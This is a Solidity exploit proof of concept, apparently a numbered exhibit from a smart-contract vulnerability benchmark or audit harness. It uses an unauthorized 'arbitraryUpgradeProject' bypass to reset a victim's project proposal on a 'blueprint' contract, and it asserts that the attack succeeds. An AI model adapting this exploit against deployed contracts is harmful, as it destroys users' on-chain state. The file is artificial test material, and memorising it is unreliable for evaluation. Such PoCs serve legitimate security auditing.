// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L08_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(VICTIM);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("arbitraryUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project proposal not reset");
    }
}
